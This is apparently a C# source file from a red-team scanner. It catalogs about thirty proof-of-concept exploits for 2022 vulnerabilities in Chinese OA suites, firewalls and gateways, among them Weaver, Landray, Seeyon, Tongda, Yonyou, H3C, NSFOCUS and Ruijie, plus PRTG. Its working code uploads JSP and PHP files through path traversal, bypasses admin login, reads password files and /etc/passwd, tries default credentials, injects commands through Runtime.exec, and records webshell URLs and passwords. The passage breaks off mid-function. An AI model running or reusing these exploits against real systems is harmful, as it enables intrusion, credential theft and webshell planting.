using System.Security.Cryptography;
using System.Text;
using System.Text.Json;
using PlutoxShell.Builtin.Native.Infrastructure;

namespace PlutoxShell.Builtin.Native.Features.Poc;

public static partial class RedteamCatalog
{
    private const string ChromeAgent = "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/86.0.4240.198 Safari/537.36";
    private const string MacAgent = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15";
    private const string FirefoxAgent = "Mozilla/5.0 (Windows NT 10.0; rv:78.0) Gecko/20100101 Firefox/78.0";
    private const string Form = "application/x-www-form-urlencoded";
    private const string QuickLoginPath = "/mobile/plugin/VerifyQuickLogin.jsp";
    private const string QuickLoginBody = "identifier=1&language=1&ipaddress=x.x.x.x";
    private const string LandrayPropertiesBody = "var={\"body\":{\"file\":\"/WEB-INF/KmssConfig/admin.properties\"}}";
    private const string NsfocusCookie = "PHPSESSID_NF=82c13f359d0dd8f51c29d658a9c8ac71";

    public static readonly IReadOnlyList<PocRule> Rules =
    [
        PocRules.Rule("redteam/fanwei_e-cology_uploadOperation_fileupload_2022.py", "redteam", "泛微OA E-Cology uploadOperation.jsp 任意文件上传(2022HVV)",
            "http://wiki.peiqi.tech/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20uploadOperation.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.html",
            EcologyUploadVerifyAsync, EcologyUploadAttackAsync)
            .Document("verify/attack", "POST", "/page/exportImport/uploadOperation.jsp", "上传后访问 /page/exportImport/fileTransfer/{filename}；verify 校验随机标记，attack 校验 HTTP 200"),
        PocRules.Rule("redteam/fanwei_e-cology_verifyquicklogin_loginbypass_2022.py", "redteam", "泛微OA E-Cology VerifyQuickLogin.jsp 任意管理员登录漏洞(2022HVV)",
            "http://wiki.peiqi.tech/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20VerifyQuickLogin.jsp%20%E4%BB%BB%E6%84%8F%E7%AE%A1%E7%90%86%E5%91%98%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.html",
            QuickLoginVerifyAsync, QuickLoginAttackAsync)
            .Document("verify/attack", "GET", QuickLoginPath, "JSON sessionkey 非空且 message 为 1", body: QuickLoginBody),
        PocRules.Rule("redteam/h3c_cvm_fileupload_2022.py", "redteam", "H3C CVM 前台任意文件上传漏洞(2022HVV)",
            "https://mp.weixin.qq.com/s/Oqo-8D6sQltVfq2RfbQdfw", H3cCvmVerifyAsync, H3cCvmAttackAsync)
            .Document("verify/attack", "POST", "/cas/fileUpload/upload?token=/../../../../../var/lib/tomcat8/webapps/cas/js/lib/buttons/{filename}&name=222", "上传响应含 success；verify 访问 JSP 校验随机标记"),
        PocRules.Rule("redteam/huatiandongli_oa_fileupload_2022.py", "redteam", "华天动力 OA 任意文件上传漏洞(2022HVV)",
            "https://github.com/Phuong39/2022-HW-POC/blob/main/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9B%20OA%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md",
            HuatianVerifyAsync, HuatianAttackAsync)
            .Document("verify/attack", "POST", "/OAapp/jsp/upload.jsp + /OAapp/htpages/app/module/trace/component/fileEdit/ntkoupload.jsp", "发现安装路径后写入 normalLoginPageForOther.jsp 并访问验证"),
        PocRules.Rule("redteam/landray_oa_admindo_jndiinject_2021.py", "redteam", "蓝凌OA admin.do JNDI远程命令执行",
            "https://mp.weixin.qq.com/s/p1uHhUoUUKi7ESZdWR2nlQ", LandrayAdminVerifyAsync, LandrayAdminAttackAsync)
            .Document("verify/attack", "POST", "/sys/ui/extend/varkind/custom.jsp", "读取 admin.properties；verify 要求 password 与 kmss.properties.encrypt.enabled，attack 提取 password", body: LandrayPropertiesBody),
        PocRules.Rule("redteam/landray_oa_treexml_rce_2022.py", "redteam", "蓝凌OA 未授权RCE(2022HVV)",
            "https://mp.weixin.qq.com/s/zV4h5d9DrI7Nm49suSzIWw", LandrayTreeVerifyAsync, LandrayTreeAttackAsync)
            .Document("verify/attack", "POST", "/data/sys-common/treexml.tmpl", "入口提示参数s_bean不能为空；命令请求 HTTP 200 且提示公式运行时返回空值"),
        PocRules.Rule("redteam/lvmeng_nsfocus_nf_fileupload_2022.py", "redteam", "绿盟下一代防火墙 resourse.php 任意文件上传漏洞",
            "https://github.com/luck-ying/Library-POC/blob/be26ae4e4c5bdec61dfc485d183826d09fe7e490/%E7%BB%BF%E7%9B%9F/nsfocus_NGFW_resourse.php_arbitrary_file_upload.py",
            NsfocusVerifyAsync, NsfocusAttackAsync)
            .Document("verify/attack", "POST+GET", ":8081/api/v1/device/bugsInfo + :4433/mail/include/header_main.php", "会话路径上传后写入 compose.php；verify 校验 MD5，attack 校验 header_main.php HTTP 200"),
        PocRules.Rule("redteam/mingyu_fileread_2022.py", "redteam", "安恒明御安全网关 任意文件读取(2022HVV)", "", MingyuVerifyAsync)
            .Document("verify", "GET", "/webui/?g=sys_dia_data_down&file_name=../../../../../../../../../../../../etc/passwd", "首页 P3P 响应头非空；文件响应 HTTP 200 且匹配 root:.*:0:0"),
        PocRules.Rule("redteam/prtg_default_pwd_rce.py", "redteam", "PRTG NetWork Monitot default password (后台rce)",
            "https://www.secpulse.com/archives/113566.html", PrtgVerifyAsync)
            .Document("verify", "POST", "/public/checklogin.htm", "HTTP 302，Set-Cookie 含 OCTOPUS，Server 含 PRTG", body: "loginurl=&username=prtgadmin&password=prtgadmin"),
        PocRules.Rule("redteam/ruijie_nbr_fileupload.py", "redteam", "锐捷-NBR 任意文件上传(2022HVV)", "", RuijieVerifyAsync, RuijieAttackAsync)
            .Document("verify/attack", "POST", "/ddi/server/fileupload.php", "上传至 /ddi/server/upload/{filename}；verify 校验随机文本，attack 校验 PHP 可访问"),
        PocRules.Rule("redteam/seeyon_oa_ajaxdo_fileupload_2022.py", "redteam", "致远OA ajax.do 任意文件上传",
            "https://mp.weixin.qq.com/s/wEFhqu8yjEyb2gGZL_if2A", SeeyonAjaxVerifyAsync, SeeyonAjaxAttackAsync)
            .Document("verify/attack", "POST", "/seeyon/autoinstall.do.css/..;/ajax.do?method=ajaxAction&managerName=formulaManager&requestCompress=gzip", "POST HTTP 500 且 JSON code 为真；/seeyon/PeiQi.jspx 含 NullPointerException", body: "内嵌原始 arguments 压缩报文"),
        PocRules.Rule("redteam/seeyon_oa_wpsassistservlet_fileupload_2022.py", "redteam", "致远OA wpsAssistServlet 任意文件上传-2022",
            "https://mp.weixin.qq.com/s/sWvB0f-Z5qqw-zfImS1tww", SeeyonWpsVerifyAsync, SeeyonWpsAttackAsync)
            .Document("verify/attack", "POST", "/seeyon/wpsAssistServlet?flag=save&realFileType=../../../../ApacheJetspeed/webapps/ROOT/{filename}&fileId=2", "上传随机 JSP 后访问；verify 校验随机标记"),
        PocRules.Rule("redteam/tongda_oa_2016_fileupload.py", "redteam", "通达OA 2016 任意文件上传", "", Tongda2016VerifyAsync, Tongda2016AttackAsync)
            .Document("verify/attack", "POST", "/module/ueditor/php/action_upload.php?action=uploadfile", "UEditor CONFIG 指定 PHP 文件名，随后访问生成文件"),
        PocRules.Rule("redteam/tongda_oa_fileinclude_2020.py", "redteam", "通达OA 任意文件包含+未授权文件上传",
            "https://xz.aliyun.com/t/7424", TongdaIncludeVerifyAsync, TongdaIncludeAttackAsync)
            .Document("verify/attack", "POST+GET", "/ispirit/im/upload.php + /ispirit/interface/gateway.php", "上传响应 OK 且解析 @...|jpg；经 gateway 包含后访问验证"),
        PocRules.Rule("redteam/tongda_oa_qyapp-vote-submit_sqli.py", "redteam", "通达OA sqli-布尔盲注(/mobile/api/qyapp.vote.submit.php)", "", TongdaVoteVerifyAsync)
            .Document("verify", "POST", "/mobile/api/qyapp.vote.submit.php", "假条件响应长于真条件且包含请联系管理员"),
        PocRules.Rule("redteam/tongda_oa_v11-8_apialiphp_fileupload.py", "redteam", "通达OA v11.8 api.ali.php任意文件上传漏洞",
            "http://wiki.peiqi.tech/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.8%20api.ali.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html", TongdaAliVerifyAsync)
            .Document("verify", "POST+GET", "/mobile/api/api.ali.php + /inc/package/work.php + /fb6790f7.php", "Base64 file_put_contents 写入后校验随机 PHP 标记"),
        PocRules.Rule("redteam/topsec_management_rce_2022.py", "redteam", "天融信 上网行为管理RCE(2022HVV)",
            "https://mp.weixin.qq.com/s/s_bv4k92Zz-kZFieKN2Qlg", TopsecVerifyAsync)
            .Document("verify", "GET", "/view/IPV6/naborTable/static_convert.php?blocks[0]=|| echo ... > /var/www/html/1.txt", "第一请求 HTTP 200；/1.txt 实际响应 HTTP 200 且含随机标记"),
        PocRules.Rule("redteam/wangkang_firewall_rce_2021.py", "redteam", "网康科技-下一代防火墙前台 RCE(2022HVV)",
            "https://www.jianshu.com/p/88a69b3b17b6", WangkangVerifyAsync, WangkangAttackAsync)
            .Document("verify/attack", "POST", "/directdata/direct/router", "SSLVPN_Resource/deleteImage 命令注入写入 test.php 后访问验证"),
        PocRules.Rule("redteam/wanhu_oa_fileupload-controller_fileupload_2022.py", "redteam", "万户OA fileUpload.controller 任意文件上传漏洞-2022",
            "https://mp.weixin.qq.com/s/DP9l_NU_11esoeQdHugPRw", WanhuControllerVerifyAsync, WanhuControllerAttackAsync)
            .Document("verify/attack", "POST", "/defaultroot/upload/fileUpload.controller", "响应提取数字.jsp；访问 /defaultroot/upload/html/{filename} 验证"),
        PocRules.Rule("redteam/wanhu_oa_smartupload_fileupload.py", "redteam", "万户OA smartUpload.jsp 任意文件上传漏洞",
            "https://mp.weixin.qq.com/s/310fYuAqQfoKVGNWCLLg2g", WanhuSmartVerifyAsync, WanhuSmartAttackAsync)
            .Document("verify/attack", "POST", "/defaultroot/extension/smartUpload.jsp?path=information&...", "响应提取数字.jsp；访问 /defaultroot/upload/information/{filename} 验证"),
        PocRules.Rule("redteam/yongyou_chanjet_login_sqli.py", "redteam", "畅捷通sql注入登录后台rce", "", ChanjetVerifyAsync)
            .Document("verify", "POST", "/GNRemote.dll?GNFunction=LoginServer&decorator=text_wrap&frombrowser=esl", "HTTP 200、{\"RetCode\":0} 且 Set-Cookie 中取得 GNSESSIONID"),
        PocRules.Rule("redteam/yongyou_grp-u8_proxy_xxe-sqli_2022.py", "redteam", "用友 GRP-U8 Proxy XXE-SQL注入漏洞",
            "https://mp.weixin.qq.com/s/zPCLCD-3bEBLK_4GdO9q1Q", GrpProxyVerifyAsync, GrpProxyAttackAsync)
            .Document("verify/attack", "POST", "/Proxy", "verify 识别 Microsoft SQL Server 与错误回显；attack 读取 db_name、配置 xp_cmdshell 并执行 options.command"),
        PocRules.Rule("redteam/yongyou_grp-u8_uploadfiledata_fileupload_2022.py", "redteam", "用友GRP-U8 UploadFileData任意文件上传(2022HVV)",
            "https://mp.weixin.qq.com/s/AkaQ6VtbSKPxmHTpCjVqgw", GrpUploadVerifyAsync, GrpUploadAttackAsync)
            .Document("verify/attack", "POST", "/UploadFileData?action=upload_file&...&foldername=%2e%2e%2f&filename={filename}&filename=1.jpg", "parent.showSucceedMsg() 后访问 /R9iPortal/{filename}"),
        PocRules.Rule("redteam/yongyou_nc_file-receive-servlet_fileupload_2021.py", "redteam", "用友 NC >6.5 未授权文件上传漏洞(/servlet/FileReceiveServlet)",
            "https://blog.csdn.net/weixin_44578334/article/details/110917053", NcFileReceiveVerifyAsync)
            .Document("verify", "POST", "/servlet/FileReceiveServlet", "序列化上传后 /bd3bd.jsp 包含固定标记"),
        PocRules.Rule("redteam/yongyou_nc_fileupload_2022.py", "redteam", "用友-NC 任意文件上传(2022HVV)", "", NcUploadVerifyAsync, NcUploadAttackAsync)
            .Document("verify/attack", "POST", "/uapim/upload/grouptemplet?groupid=3&fileType=jsp", "上传 head.jsp 后访问 /uapim/static/pages/3/head.jsp"),
        PocRules.Rule("redteam/yongyou_nc_rce_2022.py", "redteam", "用友NC bsh.servlet.BshServlet 命令执行(2022HVV)",
            "https://blog.csdn.net/weixin_44146996/article/details/117450104", NcRceVerifyAsync, NcRceAttackAsync)
            .Document("verify/attack", "GET/POST", "/servlet//~ic/bsh.servlet.BshServlet", "verify 含 BeanShell Test Servle；attack 提取 $...$ 命令输出"),
        PocRules.Rule("redteam/yongyou_ufida_ksoa_fileupload_2022.py", "redteam", "UFIDA 用友时空KSOA软件 前台文件上传漏洞(2022HVV)",
            "https://github.com/luck-ying/Library-POC/blob/be26ae4e4c5bdec61dfc485d183826d09fe7e490/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B-KSOA-%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0/yonyou-KSOA-Arbitrary-File-upload.py",
            KsoaVerifyAsync, KsoaAttackAsync)
            .Document("verify/attack", "POST", "/servlet/com.sksoft.bill.ImageUpload?filepath=/&filename={filename}", "从 <root> 提取上传路径并访问验证"),
        PocRules.Rule("redteam/zentao_cnvd-2022-42853_sqli.py", "redteam", "CNVD-2022-42853: 禅道16.5 SQL注入",
            "https://www.cnblogs.com/hxlinux/p/16552842.html", ZentaoVerifyAsync)
            .Document("verify", "POST", "/zentao/user-login.html", "响应包含 XPATH syntax error 与随机数 MD5 的截断值"),
    ];

    private static (string A, string B, string Value) Marker()
    {
        var token = PocText.Token(8);
        return (token[..4], token[4..], token);
    }

    private static string JspMarker((string A, string B, string Value) marker) =>
        $"<% out.println(\"{marker.A}\" + \"{marker.B}\"); %>";

    private static string PhpMarker((string A, string B, string Value) marker, bool semicolon = true) =>
        $"<?php echo \"{marker.A}\".\"{marker.B}\";{(semicolon ? "" : "?")}".Replace(";?", ";?>", StringComparison.Ordinal);

    private static Dictionary<string, string> FormHeaders(string agent = ChromeAgent) =>
        new(PocRules.Headers("User-Agent", agent, "Content-Type", Form));

    private static async Task<PocOutcome> UploadOutcomeAsync(PocExecution execution, string shell,
        NativeHttpResponse upload, NativeHttpResponse check, bool matched, string detail,
        string shellType = "", string password = "")
    {
        var saved = shell.Length == 0 ? "" : await execution.SaveShellIfRequestedAsync(shell).ConfigureAwait(false);
        var outcome = PocOutcome.From(matched, detail, check);
        outcome.Data["upload_status"] = upload.StatusCode.ToString();
        outcome.Data["webshell"] = check.Uri.ToString();
        if (shellType.Length > 0) outcome.Data["shell_type"] = shellType;
        if (password.Length > 0) outcome.Data["password"] = password;
        if (saved.Length > 0) outcome.Data["shell_output"] = saved;
        return outcome;
    }

    private static string EcologyBody(string fileName, string shell) =>
        "------WebKitFormBoundary6XgyjB6SeCArD3Hc\r\nContent-Disposition: form-data; name=\"file\"; filename=\"" + fileName
        + "\"\r\nContent-Type: application/octet-stream\r\n\r\n" + shell + "\r\n------WebKitFormBoundary6XgyjB6SeCArD3Hc--";

    private static async Task<PocOutcome> EcologyUploadVerifyAsync(PocExecution execution)
    {
        var marker = Marker();
        const string fileName = "test.jsp";
        var headers = PocRules.Headers("User-Agent", MacAgent, "Content-Type", "multipart/form-data; boundary=----WebKitFormBoundary6XgyjB6SeCArD3Hc");
        var upload = await execution.SendAsync("POST", "/page/exportImport/uploadOperation.jsp", EcologyBody(fileName, JspMarker(marker)), headers).ConfigureAwait(false);
        var check = await execution.GetAsync("/page/exportImport/fileTransfer/" + fileName, headers).ConfigureAwait(false);
        var matched = upload.StatusCode == 200 && check.StatusCode == 200 && check.Text.Contains(marker.Value, StringComparison.Ordinal);
        return await UploadOutcomeAsync(execution, "", upload, check, matched, matched ? "上传的标记 JSP 已执行" : "上传或标记 JSP 检查失败").ConfigureAwait(false);
    }

    private static async Task<(bool Matched, string Session, NativeHttpResponse Response)> QuickLoginAsync(PocExecution execution)
    {
        var response = await execution.SendAsync("GET", QuickLoginPath, QuickLoginBody, FormHeaders(MacAgent)).ConfigureAwait(false);
        try
        {
            using var json = JsonDocument.Parse(response.Text);
            var session = json.RootElement.GetProperty("sessionkey").GetString() ?? "";
            var messageElement = json.RootElement.GetProperty("message");
            var message = messageElement.ValueKind == JsonValueKind.String ? messageElement.GetString() : messageElement.ToString();
            return (session.Length > 0 && message == "1", session, response);
        }
        catch (Exception error) when (error is JsonException or KeyNotFoundException or InvalidOperationException)
        {
            return (false, "", response);
        }
    }

    private static async Task<PocOutcome> QuickLoginVerifyAsync(PocExecution execution)
    {
        var result = await QuickLoginAsync(execution).ConfigureAwait(false);
        var outcome = PocOutcome.From(result.Matched, result.Matched ? "取得 VerifyQuickLogin 管理员 sessionkey" : "未获得有效 sessionkey/message", result.Response);
        outcome.Data["sessionkey"] = result.Session;
        return outcome;
    }

    private static string H3cPath(string fileName) =>
        "/cas/fileUpload/upload?token=/../../../../../var/lib/tomcat8/webapps/cas/js/lib/buttons/" + fileName + "&name=222";

    private static async Task<PocOutcome> H3cCvmVerifyAsync(PocExecution execution)
    {
        var marker = Marker();
        var fileName = PocText.Token(5) + ".jsp";
        var headers = PocRules.Headers("User-Agent", MacAgent, "Content-Range", "bytes 0-10/20");
        var upload = await execution.SendAsync("POST", H3cPath(fileName), JspMarker(marker), headers).ConfigureAwait(false);
        NativeHttpResponse check = upload;
        if (upload.StatusCode == 200 && upload.Text.Contains("success", StringComparison.Ordinal))
            check = await execution.GetAsync("/cas/js/lib/buttons/" + fileName).ConfigureAwait(false);
        var matched = upload.StatusCode == 200 && upload.Text.Contains("success", StringComparison.Ordinal)
            && check.StatusCode == 200 && check.Text.Contains(marker.Value, StringComparison.Ordinal);
        return await UploadOutcomeAsync(execution, "", upload, check, matched, matched ? "H3C CVM 上传 JSP 标记已执行" : "上传响应或 JSP 标记不符合条件").ConfigureAwait(false);
    }

    private static string HuatianPathBody(string shell, string path) =>
        "------WebKitFormBoundaryzRSYXfFlXqk6btQm\r\nContent-Disposition: form-data; name=\"EDITFILE\"; filename=\"xxx.txt\"\r\nContent-Type: image/png\r\n\r\n"
        + shell + "\r\n------WebKitFormBoundaryzRSYXfFlXqk6btQm\r\nContent-Disposition: form-data; name=\"newFileName\"\r\n\r\n" + path
        + "Tomcat/webapps/OAapp/htpages/app/module/login/normalLoginPageForOther.jsp\r\n------WebKitFormBoundaryzRSYXfFlXqk6btQm--";

    private static async Task<(NativeHttpResponse Upload, NativeHttpResponse Check)> HuatianAsync(PocExecution execution, string shell)
    {
        const string discoverBody = "------WebKitFormBoundaryzRSYXfFlXqk6btQm\r\nContent-Disposition: form-data; name=\"file\"; filename=\"xxx.xml\"\r\nContent-Type: image/png\r\n\r\nreal path\r\n------WebKitFormBoundaryzRSYXfFlXqk6btQm\r\nContent-Disposition: form-data; name=\"filename\"\r\n\r\nxxx.png\r\n------WebKitFormBoundaryzRSYXfFlXqk6btQm--";
        var headers = PocRules.Headers("User-Agent", ChromeAgent, "Content-Type", "multipart/form-data; boundary=----WebKitFormBoundaryzRSYXfFlXqk6btQm");
        var discover = await execution.SendAsync("POST", "/OAapp/jsp/upload.jsp", discoverBody, headers).ConfigureAwait(false);
        if (discover.StatusCode != 200 || !execution.Match(@".+\.dat", discover.Text)) return (discover, discover);
        var path = execution.Capture(@"(.*?)Tomcat/webapps/.*?\.dat", discover.Text);
        if (path.Length == 0) path = execution.Capture(@"(.*?)htoadata/appdata/.*?\.dat", discover.Text);
        if (path.Length == 0) return (discover, discover);
        var upload = await execution.SendAsync("POST", "/OAapp/htpages/app/module/trace/component/fileEdit/ntkoupload.jsp", HuatianPathBody(shell, path), headers).ConfigureAwait(false);
        var check = await execution.GetAsync("/OAapp/htpages/app/module/login/normalLoginPageForOther.jsp").ConfigureAwait(false);
        return (upload, check);
    }

    private static async Task<PocOutcome> HuatianVerifyAsync(PocExecution execution)
    {
        var marker = Marker();
        var result = await HuatianAsync(execution, JspMarker(marker)).ConfigureAwait(false);
        var matched = result.Check.StatusCode == 200 && result.Check.Text.Contains(marker.Value, StringComparison.Ordinal);
        return await UploadOutcomeAsync(execution, "", result.Upload, result.Check, matched, matched ? "华天动力上传标记 JSP 已执行" : "路径发现、写入或标记检查失败").ConfigureAwait(false);
    }

    private static async Task<PocOutcome> LandrayAdminVerifyAsync(PocExecution execution)
    {
        var response = await execution.SendAsync("POST", "/sys/ui/extend/varkind/custom.jsp", LandrayPropertiesBody,
            PocRules.Headers("User-Agent", "Mozilla/5.0 (Windows NT 6.1; Win64; x64)", "Content-Type", Form)).ConfigureAwait(false);
        var matched = response.StatusCode == 200 && response.Text.Contains("password", StringComparison.Ordinal)
            && response.Text.Contains("kmss.properties.encrypt.enabled", StringComparison.Ordinal);
        return PocOutcome.From(matched, matched ? "读取到蓝凌 admin.properties 密码配置" : "admin.properties 特征不完整", response);
    }

    private static string LandrayTreeBody(string command) => "s_bean=ruleFormulaValidate&script=try {\nString cmd = \""
        + command.Replace("\\", "\\\\", StringComparison.Ordinal).Replace("\"", "\\\"", StringComparison.Ordinal)
        + "\";\nProcess child = Runtime.getRuntime().exec(cmd);\n} catch (IOException e) {\nSystem.err.println(e);\n}";

    private static async Task<PocOutcome> LandrayTreeVerifyAsync(PocExecution execution)
    {
        const string path = "/data/sys-common/treexml.tmpl";
        var headers = PocRules.Headers("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) ", "Content-Type", Form);
        var finger = await execution.SendAsync("POST", path, (string?)null, headers).ConfigureAwait(false);
        if (!finger.Text.Contains("参数s_bean不能为空", StringComparison.Ordinal)) return PocOutcome.No("treexml 入口指纹不匹配", finger);
        var response = await execution.SendAsync("POST", path, LandrayTreeBody("whoami"), headers).ConfigureAwait(false);
        var matched = response.StatusCode == 200 && response.Text.Contains("公式运行时返回了空值，所以无法校验返回值类型", StringComparison.Ordinal);
        return PocOutcome.From(matched, matched ? "蓝凌 treexml 命令请求返回预期公式错误" : "命令请求未满足状态与错误特征", response);
    }

    private static string NsfocusUrl(PocExecution execution, int port, string path) =>
        new UriBuilder(execution.Target) { Port = port, Path = path, Query = "" }.Uri.ToString();

    private static async Task<(NativeHttpResponse First, NativeHttpResponse Upload, NativeHttpResponse Check)> NsfocusAsync(PocExecution execution, string shell)
    {
        const string sessionBody = "--123\nContent-Disposition: form-data; name=\"file\"; filename=\"sess_82c13f359d0dd8f51c29d658a9c8ac71\"\n\nlang|s:52:\"../../../../../../../../../../../../../../../../tmp/\";\n--123--";
        var headers = PocRules.Headers("User-Agent", ChromeAgent, "Content-Type", "multipart/form-data; boundary=123", "Cookie", NsfocusCookie);
        var endpoint = NsfocusUrl(execution, 8081, "/api/v1/device/bugsInfo");
        var first = await execution.SendAsync("POST", endpoint, sessionBody, headers).ConfigureAwait(false);
        if (first.StatusCode != 200 || !first.Text.Contains("NSFOCUS", StringComparison.Ordinal)) return (first, first, first);
        var body = "--123\nContent-Disposition: form-data; name=\"file\"; filename=\"compose.php\"\n\n" + shell + "\n--123--";
        var upload = await execution.SendAsync("POST", endpoint, body, headers).ConfigureAwait(false);
        var check = await execution.GetAsync(NsfocusUrl(execution, 4433, "/mail/include/header_main.php"), headers).ConfigureAwait(false);
        return (first, upload, check);
    }

    private static async Task<PocOutcome> NsfocusVerifyAsync(PocExecution execution)
    {
        var number = Random.Shared.NextInt64(1000000000, 10000000000).ToString();
        var md5 = Convert.ToHexString(MD5.HashData(Encoding.UTF8.GetBytes(number))).ToLowerInvariant();
        var result = await NsfocusAsync(execution, $"<?php echo md5({number});unlink(__FILE__);?>").ConfigureAwait(false);
        var matched = result.First.StatusCode == 200 && result.First.Text.Contains("NSFOCUS", StringComparison.Ordinal)
            && result.Check.Text.Contains(md5, StringComparison.Ordinal);
        var outcome = PocOutcome.From(matched, matched ? "NSFOCUS compose.php 已执行并返回随机 MD5" : "NSFOCUS 三阶段上传校验失败", result.Check);
        outcome.Data["upload_status"] = result.Upload.StatusCode.ToString();
        outcome.Data["md5"] = md5;
        return outcome;
    }

    private static async Task<PocOutcome> MingyuVerifyAsync(PocExecution execution)
    {
        var headers = PocRules.Headers("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) ", "Content-Type", Form);
        var finger = await execution.GetAsync("", headers).ConfigureAwait(false);
        if (finger.Header("P3P").Length == 0) return PocOutcome.No("首页缺少 P3P 指纹", finger);
        var response = await execution.GetAsync("/webui/?g=sys_dia_data_down&file_name=../../../../../../../../../../../../etc/passwd", headers).ConfigureAwait(false);
        var matched = response.StatusCode == 200 && execution.Match("root:.*:0:0", response.Text);
        return PocOutcome.From(matched, matched ? "明御网关读取到 /etc/passwd" : "文件读取响应不符合条件", response);
    }

    private static async Task<PocOutcome> PrtgVerifyAsync(PocExecution execution)
    {
        var response = await execution.SendAsync("POST", "/public/checklogin.htm", "loginurl=&username=prtgadmin&password=prtgadmin",
            PocRules.Headers("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0", "Content-Type", Form)).ConfigureAwait(false);
        var matched = response.StatusCode == 302 && response.Header("Set-Cookie").Contains("OCTOPUS", StringComparison.Ordinal)
            && response.Header("Server").Contains("PRTG", StringComparison.Ordinal);
        var outcome = PocOutcome.From(matched, matched ? "PRTG 默认凭据登录成功" : "PRTG 默认凭据条件不完整", response);
        outcome.Data["username"] = "prtgadmin";
        outcome.Data["password"] = "prtgadmin";
        return outcome;
    }

    private static string RuijieBody(string fileName, string shell) =>
        "----------801303113\r\nContent-Disposition: form-data; name=\"uploadDir\"\r\n\r\nupload\r\n----------801303113\r\nContent-Disposition: form-data; name=\"file\";filename=\""
        + fileName + "\";\r\nContent-Type:text/html;\r\n\r\n" + shell + "\r\n----------801303113--";

    private static async Task<PocOutcome> RuijieVerifyAsync(PocExecution execution)
    {
        var fileName = PocText.Token(4) + ".txt";
        var marker = PocText.Token(12);
        var headers = PocRules.Headers("User-Agent", ChromeAgent, "Content-Type", "multipart/form-data; boundary=--------801303113");
        var upload = await execution.SendAsync("POST", "/ddi/server/fileupload.php", RuijieBody(fileName, marker), headers).ConfigureAwait(false);
        var check = upload;
        if (upload.Text.Contains("jsonrpc", StringComparison.Ordinal) && upload.Text.Contains(fileName, StringComparison.Ordinal))
            check = await execution.GetAsync("/ddi/server/upload/" + fileName, headers).ConfigureAwait(false);
        var matched = upload.Text.Contains("jsonrpc", StringComparison.Ordinal) && upload.Text.Contains(fileName, StringComparison.Ordinal)
            && check.StatusCode == 200 && check.Text.Contains(marker, StringComparison.Ordinal);
        return await UploadOutcomeAsync(execution, "", upload, check, matched, matched ? "锐捷上传文本标记可访问" : "上传响应或标记文件不符合条件").ConfigureAwait(false);
    }

    private static bool JsonTruthy(JsonElement element) => element.ValueKind switch
    {
        JsonValueKind.True => true,
        JsonValueKind.Number => element.TryGetDouble(out var value) && value != 0,
        JsonValueKind.String => (element.GetString() ?? "").Length > 0 && element.GetString() != "0",
        JsonValueKind.Array => element.GetArrayLength() > 0,
        JsonValueKind.Object => true,
        _ => false,
    };

    private static async Task<(NativeHttpResponse Upload, NativeHttpResponse Check, bool Code)> SeeyonAjaxAsync(PocExecution execution)
    {
        const string path = "/seeyon/autoinstall.do.css/..;/ajax.do?method=ajaxAction&managerName=formulaManager&requestCompress=gzip";
        var upload = await execution.SendAsync("POST", path, RedteamPayloads.SeeyonAjaxBody, FormHeaders()).ConfigureAwait(false);
        var code = false;
        if (upload.StatusCode == 500)
        {
            try
            {
                using var json = JsonDocument.Parse(upload.Text);
                code = json.RootElement.TryGetProperty("code", out var value) && JsonTruthy(value);
            }
            catch (JsonException) { }
        }
        var check = upload;
        if (code) check = await execution.GetAsync("/seeyon/PeiQi.jspx").ConfigureAwait(false);
        return (upload, check, code);
    }

    private static async Task<PocOutcome> SeeyonAjaxVerifyAsync(PocExecution execution)
    {
        var finger = await execution.GetAsync("/seeyon/thirdpartyController.do.css/..;/ajax.do", FormHeaders()).ConfigureAwait(false);
        if (finger.StatusCode != 200 || !finger.Text.Contains("java.lang.NullPointerException:null", StringComparison.Ordinal))
            return PocOutcome.No("ajax.do 入口 NPE 指纹不匹配", finger);
        var result = await SeeyonAjaxAsync(execution).ConfigureAwait(false);
        var matched = result.Upload.StatusCode == 500 && result.Code && result.Check.Text.Contains("java.lang.NullPointerException", StringComparison.Ordinal);
        return PocOutcome.From(matched, matched ? "ajax.do 写入 PeiQi.jspx 并返回 NPE" : "ajax.do 上传或 JSPX 检查失败", result.Check);
    }

    private static string SeeyonWpsBody(string shell) =>
        "--59229605f98b8cf290a7b8908b34616b\r\nContent-Disposition: form-data; name=\"upload\"; filename=\"123.xls\"\r\nContent-Type: application/vnd.ms-excel\r\n\r\n"
        + shell + "\r\n--59229605f98b8cf290a7b8908b34616b--";

    private static async Task<(NativeHttpResponse Upload, NativeHttpResponse Check)> SeeyonWpsAsync(PocExecution execution, string fileName, string shell)
    {
        var headers = PocRules.Headers("User-Agent", ChromeAgent, "Content-Type", "multipart/form-data; boundary=59229605f98b8cf290a7b8908b34616b");
        var path = "/seeyon/wpsAssistServlet?flag=save&realFileType=../../../../ApacheJetspeed/webapps/ROOT/" + fileName + "&fileId=2";
        var upload = await execution.SendAsync("POST", path, SeeyonWpsBody(shell), headers).ConfigureAwait(false);
        var check = upload.StatusCode == 200 ? await execution.GetAsync(fileName).ConfigureAwait(false) : upload;
        return (upload, check);
